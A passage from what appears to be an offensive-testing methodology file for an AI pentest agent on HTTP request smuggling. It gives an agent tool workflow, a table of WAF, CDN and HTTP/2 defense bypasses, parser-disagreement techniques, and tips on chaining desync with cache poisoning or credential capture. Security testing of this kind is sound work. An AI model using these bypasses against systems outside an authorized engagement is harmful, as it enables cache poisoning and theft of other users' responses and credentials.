   variant, `action="checkpoint"` and `action="screenshot"` for evidence, `action="har"` when the
   pooled request order matters.
6. `oob_create` with a `purpose` and short `ttl_minutes` when the only signal is blind; read
   `configured` first, then `oob_hits` with `token`, `after_id` and `wait_seconds` until a hit or the
   budget ends.
7. `record_fact` once per endpoint: `summary` the conclusion, `detail` the variant, exact bytes and
   pair fingerprints, `evidence` the one line with the delay or inner-response path, `confidence`
   `observed` or `inferred`.
8. `report_finding` with `vulnclass`, a title-style `name` within 96 characters, `severity`, `summary`,
   `evidence`, `description` (which parsers disagree and on what), `impact` (what was reached, whose
   bytes were captured) and `remediation`.
9. `bind_finding_traffic` with the standalone `finding_id` and `traffic_refs` roles `baseline`,
   `proof`, `verification` or `supporting`; then `get_finding_traffic` and `update_finding_report`
   with the version actually read.
10. `honeypot_check` before a sweep on an unfamiliar host; `prove_goal` or `goal_met` only when the
    inner request reached something, not when a delay appeared.

## Defense-bypass pairs

| Defense | Bypass | Example |
|---|---|---|
| WAF strips duplicate TE | Obfuscation: space before colon, tab, mixed case | `Transfer-Encoding : chunked` passes and the peer ignores it |
| Front end normalizes CL/TE | H2 downgrade with `content-length` and a disagreeing DATA frame | The edge cannot normalize what H2 framing defines |
| HTTP/2 only up front | h2c cleartext upgrade | The upgrade path can bypass TLS-only rules |
| No keep-alive | Browser-powered desync | The browser reuses connections regardless of `Connection: close` |
| TE value validation | obs-fold continuation | Validator reads line one; the parser folds the rest (CVE-2022-32213 pattern) |
| Chunk size validation | Chunk extension with a bare LF | The proxy ends at LF, the origin at CR |
| CDN request normalization | Config-to-egress injection | `\x0d\x0a` in a transform rule value becomes CRLF |
| Negative caching disabled | Bare CR method line | The `501` may not be stored, the response-queue effect still works |

## Bypass techniques

- Duplicate `Content-Length` with different values: first-wins and last-wins parsers differ.
- Chunk extensions with unusual bytes: parsers disagree on the byte allowance after `;`.
- Trailer headers after the final chunk: some hops process them as headers.
- obs-fold: deprecated but still accepted by llhttp and some Apache configs.
- Absolute-form request line versus origin-form: routing and keying can differ.
- `HEAD` and `GET` on the same path: a body consumed on one is left on the other.
- Hop-by-hop headers the edge forwards anyway: `Connection` tokens, `TE`, `Upgrade`.

## Tooling in this image

| Tool | Availability | Use |
|---|---|---|
| `python3` stdlib sockets | in image | Framing tests: exact bytes, timing, follow-up reads |
| `node` 20 built-in `http2` | in image | H2 downgrade: DATA frames disagreeing with `content-length` |
| `curl` | in image | Header pass-through checks and baseline pairs; it re-frames bodies |
| `printf` piped into `nc` | in image | One-shot cleartext probes and the pause shape |
| Burp HTTP Request Smuggler | not installed | If present, treat `Firm` as a lead and replay by hand |
| `smuggler.py`, `h2csmuggler`, `http-garden` | not installed | Their corpora are reproducible by hand from Tests 1 to 4 |

Do not fake a tool result. The platform records traffic that crossed the proxy, so the raw transcript
is the evidence and `traffic_search` the corroboration.

## Corpus basis

Records that name framing directly are few; `http-desync-and-cache` holds the algebra the rest of the
method needs. What each record establishes here:

| Id | What it establishes in this file |
|---|---|
| `vendor-004` | Parser and semantic ambiguity dominated 2024's technique index, with Apache Confusion Attacks, protocol-level smuggling and TE.0 as live classes; it also records that a researcher judged TE.0 unexploitable and was wrong. A framing family is retired by a probe, not by reasoning: hence the ladder and the TE.0 row. |
| `vendor-003` | Timing oracles are practical once jitter is removed and the measurement is response order rather than absolute time. Test 1's timing discipline follows. |
| `given-007` | One timing observation is indistinguishable from noise; a doubled payload must show a doubled effect to be attributable. That is the standard Test 1 enforces on its delay. |
| `vendor-019` | Front-end header-size limits bound what an oversized header carries and apply again to h2 continuations. That caps the ladder and makes a `431` a measurement. |
| `vendor-021` | Routing shadow: a protected backend is often reachable through a less restricted rule. An inner `GET /admin` that answers is a routing claim first; test the origin's own check before claiming an authorization bypass. |
| `vendor-001` | Cache key and cache rule are computed by a different URL parser than the origin's router: the premise of Test 7's cache seed, where the inner request's path chooses the key. |
| `synack-024` | A cache keys only some request parts and a cache-buster is not a defence on every CDN: the caveat that a buster can keep your own fetch off the poisoned key. |
| `vendor-026` | Treating a class as probably not exploitable is a bet on validation cost. Here the cost is a socket and ten seconds, which is why every ladder row is run. |

## Pro tips

1. Start with timing: safest probe, and it answers the direction question before any state-changing
   byte.
2. Test both directions. A pair that fails CL.TE can still be TE.CL; the pair is asymmetric more often
   than not.
3. CL.0 is the most underrated variant: sweep every endpoint that does not expect a body.
4. After any framing CVE patch, re-test obs-fold, bare LF in chunk extensions, chunk extensions and
   continuation lines against the patched build. Patch bypass is the highest-return workflow here.
5. The bare CR method line survives when every header rule is normalized; test it on every
   CDN-fronted target.
6. If CL.0 works, the browser variant works too. Confirm the server half first, then delivery.
7. Staging hosts usually run a different proxy config: test every discovered host, not just the primary
   domain.
8. Cache seeding is what separates a delay from mass impact: one inner request can poison a key every
   user requests.
9. Keep the client honest: any library that recomputes `Content-Length` makes a vulnerable server look
   safe, and a `curl` result is a header claim, not a framing claim.
10. Stop after the first bounded victim read; a second foreign response is an incident, not a stronger
    proof.

## Summary

Request smuggling exploits framing disagreement between HTTP implementations. Classic variants
(CL.TE, TE.CL, TE.TE) target header conflicts. Body-length variants (CL.0, 0.CL, TE.0) target
assumptions about whether a body is read. HTTP/2 variants target the downgrade from frames to text.
Pause-based and browser-powered variants target timeouts and connection pools. Any protocol
translation boundary is a smuggling surface. Prove the server-side effect, bound the victim read, then
chain with cache poisoning or credential capture for the severity that matters.

## See also

- `http-desync-and-cache` (framing algebra, queue class, safety rules)
- `http2-desync` (HPACK, h2c deep dive)
- `cache-poisoning` (the storage half of a cache seed)
- `web-cache-deception` (the cross-user read after a seed)
- `parser-differential-kit` (the general one-variable method)
- `crlf-injection`, `header-injection` (bare CR/LF as their own primitives)
